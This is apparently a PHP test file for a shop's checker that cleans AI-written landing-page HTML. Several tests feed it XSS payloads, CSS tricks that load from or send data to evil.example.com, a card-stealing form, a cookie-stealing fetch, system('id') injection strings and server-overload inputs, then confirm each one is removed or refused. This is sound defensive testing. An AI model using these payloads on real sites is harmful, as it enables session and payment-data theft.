<?php

use App\Domain\Access\Role;
use App\Domain\Catalog\Models\Product;
use App\Domain\Landing\Design\DesignChecker;
use App\Domain\Landing\Design\DesignPrompt;
use App\Domain\Landing\LandingPages;
use App\Domain\Landing\Models\LandingPage;
use App\Domain\Landing\Models\LandingPageDesign;
use App\Livewire\Admin\Landing\Create as LandingCreate;
use App\Livewire\Admin\Landing\Design as LandingDesign;
use App\Models\User;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Storage;
use Illuminate\Support\Str;
use Livewire\Livewire;

/** A page the way a careful AI would write it from our prompt. */
function goodDesign(): string
{
    return <<<'HTML'
    <!DOCTYPE html>
    <html lang="bn"><head><meta charset="utf-8"><title>x</title>
    <style>
      body { margin: 0; background: #fffbeb; font-family: 'Baloo Da 2', sans-serif; }
      .btn { background: var(--accent); color: #fff; padding: 14px 28px; border-radius: 12px; }
    </style></head>
    <body>
      <section class="hero" data-animate="up">
        <h1>{{product_name}}</h1>
        <p>মাত্র {{ Price }} <s>{{old_price}}</s></p>
        <img data-photo="hero" data-shape="square" alt="পণ্যের মূল ছবি">
        <a class="btn" href="#order">অর্ডার করুন</a>
        <a href="tel:{{phone}}">কল করুন</a>
      </section>
      <section><h2>ক্রেতাদের মতামত</h2><div data-photos="reviews" data-show="grid" data-shape="natural" data-note="রিভিউর স্ক্রিনশট"></div></section>
      <div data-video></div>
      {{order_form}}
    </body></html>
    HTML;
}

/** Save a checked design on a page the way the design screen does. */
function saveDesign(LandingPage $page, string $file, array $extra = []): void
{
    $report = DesignChecker::check($file);
    expect($report->errors)->toBe([]);
    $page->design()->create(['html' => $report->html, 'css' => $report->css, 'signature' => LandingPageDesign::sign($report->html, $report->css), 'slots' => $report->slots] + $extra);
    $page->unsetRelation('design');
}

beforeEach(function () {
    Storage::fake(config('hellosquare.media_disk'));
    $this->product = Product::query()->create(['type' => 'simple', 'name' => 'Sundarban honey', 'slug' => 'honey-'.Str::random(4), 'price' => 90000, 'status' => 'active', 'published_at' => now()->subDay()]);
    $this->image = $this->product->images()->create(['path' => 'p/honey-large.webp', 'sizes' => ['large' => 'p/honey-large.webp', 'card' => 'p/honey-large.webp'], 'position' => 0]);
    $this->page = app(LandingPages::class)->blank('Honey offer', $this->product);
    $this->page->products()->update(['offer_price' => 75000]);
});

it('refuses a file that would break the shop, and says how to fix it (LND-100)', function () {
    $bad = DesignChecker::check('<html><body><h1>Honey ৳900</h1><form><input name="phone"></form>{{order_form}} {{order_form}} {{discount}}</body></html>');

    expect($bad->ok())->toBeFalse()
        ->and(implode(' ', $bad->errors))->toContain('written 2 times')->toContain('{{discount}}')->toContain('no order button')
        ->and($bad->html)->toBe('')
        ->and($bad->fixMessage())->toContain('1. ')->toContain('complete HTML file again');

    expect(DesignChecker::check('just some words')->errors[0])->toContain('not an HTML page')
        ->and(DesignChecker::check('<p>hi</p><a href="#order">x</a>')->errors[0])->toContain('order form marker is missing')
        ->and(DesignChecker::check(str_repeat('<p>a</p>', 60000))->errors[0])->toContain('too big');
});

it('cleans a design: no code, no outside files, no forms, only photo places (LND-101)', function () {
    $report = DesignChecker::check('```html'."\n".'<html><head><link rel="stylesheet" href="https://example.com/a.css">
        <style>@import url("https://example.com/f.css"); body{background:url(https://example.com/bg.png)} html{color:red} .x{}</style><style>.y{color:blue}</style></head>
        <body><div onclick="steal()"><script>fetch("https://example.com/"+document.cookie)</script>
        <img src="https://example.com/track.gif"><img data-photo="My Hero!" data-shape="round" src="https://example.com/h.png" alt="hero">
        <iframe src="https://example.com"></iframe><form action="https://example.com"><input name="card"></form>
        <a href="https://example.com/phish">win</a><a href="javascript:alert(1)">js</a><a href="#order">order</a><a href="https://wa.me/8801700000000">wa</a>
        <p style="position:fixed">দাম ১২০০ টাকা</p></div>{{order_form}}</body></html>'."\n".'```');

    expect($report->ok())->toBeTrue();
    expect($report->html)
        ->not->toContain('<script')->not->toContain('onclick')->not->toContain('example.com/track')->not->toContain('<iframe')
        ->not->toContain('<form')->not->toContain('<input')->not->toContain('phish')->not->toContain('javascript:')
        ->not->toContain('src=')
        ->toContain('data-photo="my-hero"')->toContain('data-shape="natural"')
        ->toContain('href="#order"')->toContain('https://wa.me/8801700000000')->toContain('data-order-form');
    expect($report->css)
        ->not->toContain('@import')->not->toContain('example.com')->not->toContain('<')
        ->toContain('.hs-body{background:none}')->toContain(':host{color:red}')->toContain('.y{color:blue}');
    expect($report->slots)->toHaveCount(1)
        ->and($report->slots[0])->toMatchArray(['name' => 'my-hero', 'kind' => 'photo', 'shape' => 'natural', 'note' => 'hero']);
    expect(implode(' ', $report->notes))->toContain('JavaScript was removed')->toContain('own form')->toContain('switched off')->toContain('typed by hand');

    // CSS can never close its style tag.
    expect(DesignChecker::cleanCss('.a{}</style><script>alert(1)</script>')[0])->not->toContain('<');
});

it('writes a prompt with the product, the photos and the rules that protect the shop (LND-102)', function () {
    $prompt = DesignPrompt::build($this->page->load('products.product'), ['product_photos' => 5, 'review_photos' => 3, 'has_video' => true]);

    expect($prompt)->toContain('Sundarban honey')->toContain('about 5 product photos')->toContain('about 3 screenshots')
        ->toContain('{{order_form}} exactly once')->toContain('{{price}}')->toContain('href="#order"')
        ->toContain('data-photo=')->toContain('data-photos=')->toContain('<div data-video></div>')
        ->toContain("'Baloo Da 2'")->toContain('No JavaScript');
    // The prompt never carries the price: the shop fills it in.
    expect($prompt)->not->toContain('900')->not->toContain('750');
    expect(mb_strlen($prompt))->toBeLessThan(3200);
});

it('starts a page for an own design from the new landing page screen (LND-103)', function () {
    Livewire::actingAs(staff(Role::Manager))->test(LandingCreate::class)
        ->set('title', 'Dates offer')
        ->set('productId', $this->product->id)
        ->set('template', 'ai')
        ->call('create')
        ->assertHasNoErrors();

    $page = LandingPage::query()->where('title', 'Dates offer')->firstOrFail();
    expect($page->status)->toBe('draft')
        ->and($page->sections()->count())->toBe(0)
        ->and($page->products()->count())->toBe(1);
});

it('takes the file through check, photos, preview and publish (LND-104)', function () {
    $manager = staff(Role::Manager);

    $screen = Livewire::actingAs($manager)->test(LandingDesign::class, ['landingPage' => $this->page])
        ->assertSet('step', 'prompt')
        ->assertSee('Sundarban honey')
        ->set('reviewPhotos', 6)
        ->call('saveAnswers')
        ->assertSet('step', 'file')
        // A broken file is not saved, and the owner gets a message for their AI.
        ->set('code', '<html><body><h1>Hi</h1></body></html>')
        ->call('check')
        ->assertSee('to fix before this page can be used')
        ->assertSee('complete HTML file again');
    expect($this->page->fresh()->usesOwnDesign())->toBeFalse();

    $screen->set('code', goodDesign())
        ->call('check')
        ->assertHasNoErrors()
        ->assertSee('No problems. This page can be used.')
        ->call('go', 'photos')
        ->assertSet('step', 'photos')
        ->assertSee('পণ্যের মূল ছবি')
        ->assertSee('রিভিউর স্ক্রিনশট');

    $design = $this->page->fresh()->design;
    expect($design->isReady())->toBeTrue()
        ->and(array_column($design->slots, 'name'))->toBe(['hero', 'reviews'])
        ->and($design->answers['review_photos'])->toBe(6)
        ->and($design->emptySlots())->toBe(['hero', 'reviews']);

    $screen->call('useProductPhoto', 'hero', $this->image->id)
        ->call('useProductPhoto', 'hero', 999999)          // not a photo of this page's products
        ->call('useProductPhoto', 'nope', $this->image->id) // not a photo place of this design
        ->call('startPhotos', 'reviews')
        ->set('photoUploads', [UploadedFile::fake()->image('r1.jpg', 600, 900), UploadedFile::fake()->image('r2.jpg', 600, 900)])
        ->assertHasNoErrors()
        ->set('videoUrl', 'https://example.com/video')
        ->call('saveVideo')
        ->assertHasErrors('videoUrl')
        ->set('videoUrl', 'https://www.youtube.com/watch?v=dQw4w9WgXcQ')
        ->call('saveVideo')
        ->assertHasNoErrors()
        ->call('publish');

    $design = $design->fresh();
    expect($design->photos['hero'])->toBe(['p:'.$this->image->id])
        ->and($design->photos['reviews'])->toHaveCount(2)
        ->and($design->photos['reviews'][0])->toMatch('/^landing\/.+\.webp$/')
        ->and($this->page->fresh()->status)->toBe('active');

    // A new file keeps the photos of places that kept their name, and drops the rest.
    Livewire::actingAs($manager)->test(LandingDesign::class, ['landingPage' => $this->page->fresh()])
        ->assertSet('step', 'preview')
        ->call('go', 'file')
        ->set('code', str_replace('data-photos="reviews"', 'data-photos="proof"', goodDesign()))
        ->call('check');
    expect(array_keys($design->fresh()->photos))->toBe(['hero']);
});

it('shows shoppers the design with the shop’s own order form, prices and photos (LND-105)', function () {
    $this->page->update(['status' => 'active']);
    saveDesign($this->page, goodDesign(), ['photos' => ['hero' => ['p:'.$this->image->id, '../../etc/passwd']], 'video_url' => 'https://youtu.be/dQw4w9WgXcQ']);
    settings()->set('business.phone', '01700000000');
    app()->forgetScopedInstances();

    $html = $this->get('/landing/'.$this->page->slug)->assertOk()
        ->assertSee('shadowrootmode="open"', false)
        ->assertSee('<h1>Sundarban honey</h1>', false)
        ->assertSee('৳750')->assertSee('<s>৳900</s>', false)
        ->assertSee('href="tel:01700000000"', false)
        ->assertSee('id="order"', false)
        ->assertSee('youtube-nocookie.com/embed/dQw4w9WgXcQ', false)
        ->assertSee("font-family:'Baloo Da 2'", false)          // the font the design uses is loaded
        ->assertSee('.hs-body { margin: 0;', false)
        ->assertSeeLivewire('storefront.landing-order')
        ->getContent();

    expect($html)->toContain('p/honey-large.webp')
        ->not->toContain('passwd')
        ->not->toContain('{{')
        ->not->toContain('hs-slot-empty"')            // the empty review gallery is hidden from shoppers
        ->not->toContain('data-photos="reviews"')
        ->not->toContain('ক্রেতাদের মতামত');          // nor a heading left with nothing under it

    // Staff who manage landing pages can ask to see the empty places; shoppers cannot.
    expect($this->get('/landing/'.$this->page->slug.'?slots=1')->getContent())->not->toContain('Photos: reviews');
    $this->actingAs(staff(Role::Manager))->get('/landing/'.$this->page->slug.'?slots=1')->assertSee('Photos: reviews — রিভিউর স্ক্রিনশট');
});

it('keeps the design screen to staff who manage landing pages, and copies a design with its page (LND-106)', function () {
    $this->actingAs(User::factory()->create())->get(route('admin.landing.design', $this->page->id))->assertForbidden();
    $this->actingAs(staff(Role::Manager))->get(route('admin.landing.design', $this->page->id))->assertOk()->assertSee('Copy this to your AI');

    saveDesign($this->page, goodDesign(), ['photos' => ['hero' => ['p:'.$this->image->id]]]);
    $copy = app(LandingPages::class)->copy($this->page->fresh(), 'Honey offer 2');

    expect($copy->usesOwnDesign())->toBeTrue()
        ->and($copy->design->photos)->toBe(['hero' => ['p:'.$this->image->id]])
        ->and($copy->status)->toBe('draft');

    Livewire::actingAs(staff(Role::Manager))->test(LandingDesign::class, ['landingPage' => $copy])->call('removeDesign');
    expect($copy->fresh()->usesOwnDesign())->toBeFalse();
});

it('keeps the order form outside the design, between its two pieces (LND-107)', function () {
    $this->page->update(['status' => 'active']);
    saveDesign($this->page, '<html><body><div class="wrap" id="w"><section><h1>উপরে</h1><a href="#order">অর্ডার</a>{{order_form}}<p>নিচে</p></section></div></body></html>');

    $report = DesignChecker::check('<html><body><div class="wrap"><a href="#order">o</a>{{order_form}}<p>after</p></div></body></html>');
    expect(implode(' ', $report->notes))->toContain('moved out to stand on its own')
        ->and($report->html)->toBe('<div class="wrap"><a href="#order" rel="noopener noreferrer">o</a></div><div data-order-form="1"></div><div class="wrap"><p>after</p></div>');

    $html = $this->get('/landing/'.$this->page->slug)->assertOk()->getContent();
    $first = strpos($html, 'shadowrootmode="open"');
    $form = strpos($html, 'data-landing-order');
    $second = strpos($html, 'shadowrootmode="open"', $first + 10);
    $firstEnd = strpos($html, '</template>', $first);

    // design piece 1 (closed) … the shop's form … design piece 2: the form is in neither.
    expect($first)->toBeInt()->and($second)->toBeInt()
        ->and($firstEnd)->toBeLessThan($form)
        ->and($form)->toBeLessThan($second)
        ->and(substr_count($html, 'data-landing-order'))->toBe(1)
        ->and($html)->not->toContain('<slot')
        ->and(strpos($html, 'উপরে'))->toBeLessThan($form)
        ->and(strpos($html, 'নিচে'))->toBeGreaterThan($second);
    // The guard that pins each piece in place has a name made new for every visit.
    preg_match_all('/@layer (g[0-9a-f]{16}) \{/', $html, $a);
    preg_match_all('/@layer (g[0-9a-f]{16}) \{/', $this->get('/landing/'.$this->page->slug)->getContent(), $b);
    expect($a[1])->toHaveCount(2)->and($a[1][0])->not->toBe($b[1][0]);
});

it('lets nothing in a design run code, reach another website or carry a form (LND-108)', function () {
    $attacks = [
        '<script>alert(1)</script><SCRIPT SRC=//evil.example.com/x.js></SCRIPT><scr<script>ipt>alert(1)</scr</script>ipt>',
        '<img src=x onerror=alert(1)><img data-photo="a" src="https://evil.example.com/p.gif" srcset="https://evil.example.com/p 1x" onload=alert(1) onerror=alert(1)>',
        '<svg onload=alert(1)><script>alert(1)</script><a xlink:href="javascript:alert(1)">x</a><foreignObject><iframe srcdoc="<script>alert(1)</script>"></iframe></foreignObject></svg>',
        '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>',
        '<noscript><p title="</noscript><img src=x onerror=alert(1)>">x</p></noscript>',
        '<textarea><p title="</textarea><img src=x onerror=alert(1)>"></textarea><xmp><p title="</xmp><img src=x onerror=alert(1)>"></xmp>',
        '<title><p title="</title><img src=x onerror=alert(1)>"></title><plaintext>',
        '<template><script>alert(1)</script></template><template shadowrootmode="open"><slot></slot><style>*{display:none}</style></template></template><script>alert(2)</script>',
        '<a href="javascript:alert(1)">a</a><a href="jav&#x09;ascript:alert(1)">b</a><a href=" JaVaScRiPt:alert(1)">c</a><a href="data:text/html,<script>alert(1)</script>">d</a><a href="vbscript:x">e</a>',
        '<a href="https://evil.example.com/login">win a prize</a><a href="//evil.example.com">x</a><a href="https://wa.me.evil.example.com/1">y</a><a href="tel:017;javascript:alert(1)">z</a>',
        '<a href="{{product_name}}">x</a><a href="{{phone}}">y</a><div style="color:{{product_name}}" title="{{shop_name}}">z</div>',
        '<meta http-equiv="refresh" content="0;url=https://evil.example.com"><base href="https://evil.example.com/"><link rel="stylesheet" href="https://evil.example.com/a.css">',
        '<form action="https://evil.example.com/steal" method="post"><input name="card"><select name="s"><option>1</option></select><textarea name="t"></textarea><button formaction="https://evil.example.com">go</button></form>',
        '<iframe src="https://evil.example.com"></iframe><object data="https://evil.example.com/x.swf"></object><embed src="https://evil.example.com/x"><video src="https://evil.example.com/v.mp4" autoplay></video><audio src="https://evil.example.com/a.mp3"></audio>',
        '<div style="background:url(https://evil.example.com/t.gif)">a</div><div style="background:image-set(\'https://evil.example.com/t.gif\' 1x)">b</div><div style="background:\\75rl(https://evil.example.com/t)">c</div><div style="x:expression(alert(1));behavior:url(x.htc)">d</div>',
        '<div contenteditable="true" autofocus onfocus="alert(1)" tabindex="1" draggable="true" ondragstart="alert(1)" popover id="p">x</div>',
        '<!--[if lt IE 9]><script>alert(1)</script><![endif]--><!-- --!><img src=x onerror=alert(1)><?php system("id"); ?><?xml-stylesheet href="https://evil.example.com/x.xsl"?>',
        '@php system("id"); @endphp {!! $x !!} <?= 1 ?> @include("livewire.admin.settings") <x-icon name="x" /> <livewire:admin.settings />',
        '<details open ontoggle=alert(1)><summary>x</summary></details><marquee onstart=alert(1)>x</marquee><body onload=alert(1)><frameset onload=alert(1)>',
        '<div data-order-form="1" onclick="alert(1)"></div><div data-photos="x" data-note="<img src=x onerror=alert(1)>"><script>alert(1)</script></div>',
    ];
    $css = '@import "https://evil.example.com/a.css"; @\\69mport url(https://evil.example.com/b.css); @font-face{font-family:x;src:url(https://evil.example.com/f.woff)}
        @namespace svg url(http://www.w3.org/2000/svg); @property --x { syntax: "<url>"; inherits: true; initial-value: url(https://evil.example.com/p) }
        @layer base { :host{margin:-900px!important} } .a{background:\\75rl(https://evil.example.com/a)} .b{background:U\\52L(https://evil.example.com/b)}
        .c{background:image-set("https://evil.example.com/c.png" 1x)} .d{background:-webkit-image-set(url(https://evil.example.com/d.png) 1x)} .e{cursor:url(https://evil.example.com/e.cur),auto}
        .f{background:u/**/rl(https://evil.example.com/f)} .g{content:url(//evil.example.com/g)} .h{background:url( "https://evil.example.com/h" )} .i{background:url(https://evil.example.com/i
        .j{list-style:src("https://evil.example.com/j")} .k{-moz-binding:url(https://evil.example.com/x.xml#x)} .l{width:expression(alert(1))} </style><script>alert(1)</script>';

    // The order place comes first: some of these swallow everything written after them.
    $file = fn (string $body) => '<html><head><style>'.$css.'</style></head><body><a href="#order">order</a>{{order_form}}'.$body.'</body></html>';
    $report = DesignChecker::check($file(implode("\n", $attacks)));
    expect($report->ok())->toBeTrue();
    $out = $report->html;
    foreach ($attacks as $attack) {
        $one = DesignChecker::check($file($attack));
        expect($one->ok())->toBeTrue();
        $out .= "\n".$one->html;
    }

    // A photo note is kept as a plain label (no markup characters); its words are not code.
    $labels = '/ (data-note|alt)="[^"<>]*"/';
    expect($out)->toContain('data-note="img src=x onerror=alert(1)"');
    $out = (string) preg_replace($labels, '', $out);
    // Styles written on an element are judged with the other styles, below.
    preg_match_all('/ style="([^"]*)"/', $out, $inline);
    $styles = $report->css."\n".html_entity_decode(implode("\n", $inline[1]), ENT_QUOTES);
    $out = (string) preg_replace('/ style="[^"]*"/', '', $out);

    foreach (['<script', '<svg', '<math', '<iframe', '<object', '<embed', '<video', '<audio', '<form', '<input', '<select', '<textarea', '<button', '<meta', '<base', '<link',
        '<style', '<noscript', '<template', '<xmp', '<title', '<plaintext', '<marquee', '<frameset', '<!--', '<?', 'javascript:', 'vbscript:', 'data:text', 'srcdoc', 'srcset',
        ' src=', 'evil.example.com', 'expression(', 'url(', 'image-set(', '\\', 'contenteditable', 'autofocus', 'tabindex', 'formaction', 'popover', 'xlink'] as $never) {
        expect(stripos($out, $never))->toBeFalse("“{$never}” survived the check");
    }
    // In the styles an address may be left as dead words, but never inside anything that loads it.
    foreach (['<', '\\', 'url(', 'image-set(', 'src(', 'expression(', '@import', '@font-face', '@namespace', '@property', '@layer', '@charset', '-moz-binding', 'behavior:'] as $never) {
        expect(stripos($styles, $never))->toBeFalse("“{$never}” survived in the styles");
    }
    expect($styles)->toContain('75rl(')->not->toMatch('/@(?!media\\b|keyframes\\b|-webkit-keyframes\\b|supports\\b|container\\b)/i');
    // No attribute that starts a handler, and no marker left inside an attribute.
    expect($out)->not->toMatch('/<[^>]*\\son[a-z]+\\s*=/i')->not->toMatch('/<[^>]*=\\s*"[^"]*\\{\\{/');
    // What looked like template code is plain, escaped text: the file is never read as a template.
    expect($out)->toContain('@php system')->toContain('{!! $x !!}')->not->toContain('<x-icon')->not->toContain('<livewire');

    $this->page->update(['status' => 'active']);
    saveDesign($this->page, $file($attacks[17]));
    $page = $this->get('/landing/'.$this->page->slug)->assertOk()->assertSee('@php system')->getContent();
    expect($page)->not->toContain('alert(1)</script>')->not->toContain('//evil.example.com/x.js');
});

it('refuses files built to overload the server, quickly (LND-109)', function () {
    $wrap = fn (string $x) => '<html><body>'.$x.'<a href="#order">o</a>{{order_form}}</body></html>';
    $bombs = [
        str_repeat('<style>', 40000),
        str_repeat('<head ', 60000),
        '<p>'.str_repeat('<a x', 60000),
        str_repeat('<div>', 4000).'x'.str_repeat('</div>', 4000),
        str_repeat('<div>', 70).'x'.str_repeat('</div>', 70),
        str_repeat('<b>x</b>', 6000),
        str_repeat('{{a}}', 60000),
        '<style>'.str_repeat('url(', 30000).'</style>',
        '<style>'.str_repeat('"\\', 50000).'</style><p>x</p>',
        '<style>'.str_repeat('/*', 60000).'</style><p>x</p>',
        '<a '.str_repeat(' o', 150000),
    ];
    foreach ($bombs as $i => $bomb) {
        $start = microtime(true);
        $report = DesignChecker::check($wrap($bomb));
        expect(microtime(true) - $start)->toBeLessThan(3.0, "file $i took too long");
        if ($i < 7) {
            expect($report->ok())->toBeFalse("file $i should be refused");
        }
    }

    // The biggest page that is still allowed is checked in good time too.
    $big = $wrap(str_repeat('<section class="s" style="color:red"><h2>শিরোনাম</h2><p>লেখা</p></section>', 1500));
    $start = microtime(true);
    expect(DesignChecker::check($big)->ok())->toBeTrue()->and(microtime(true) - $start)->toBeLessThan(5.0);
});

it('does not show a design that was changed behind the check, and limits how often files are checked (LND-110)', function () {
    $this->page->update(['status' => 'active']);
    saveDesign($this->page, goodDesign());
    expect($this->page->fresh()->usesOwnDesign())->toBeTrue();

    // Someone edits the saved row directly (another program, a hand edit, an attacker with database access).
    $this->page->design()->update(['html' => '<h1>hacked</h1><script>alert(1)</script>']);
    expect($this->page->fresh()->usesOwnDesign())->toBeFalse()
        ->and($this->page->fresh()->design->wasAltered())->toBeTrue();
    $this->get('/landing/'.$this->page->slug)->assertOk()->assertDontSee('hacked')->assertDontSee('alert(1)', false)->assertSeeLivewire('storefront.landing-order');
    Livewire::actingAs(staff(Role::Manager))->test(LandingDesign::class, ['landingPage' => $this->page->fresh()])
        ->assertSet('step', 'file')->assertSee('no longer matches the one that was checked');
    $this->page->design()->update(['html' => DesignChecker::check(goodDesign())->html, 'css' => '*{background:url(https://evil.example.com/x)}']);
    expect($this->page->fresh()->usesOwnDesign())->toBeFalse();

    $screen = Livewire::actingAs(staff(Role::Manager))->test(LandingDesign::class, ['landingPage' => $this->page]);
    for ($i = 0; $i < 20; $i++) {
        $screen->set('code', '<p>x</p>')->call('check')->assertHasNoErrors('code');
    }
    $screen->set('code', goodDesign())->call('check')->assertHasErrors('code');

    // Without the permission no action of the screen does anything, even on a screen already open.
    $outsider = User::factory()->create();
    Livewire::actingAs($outsider)->test(LandingDesign::class, ['landingPage' => $this->page])->assertForbidden();
});
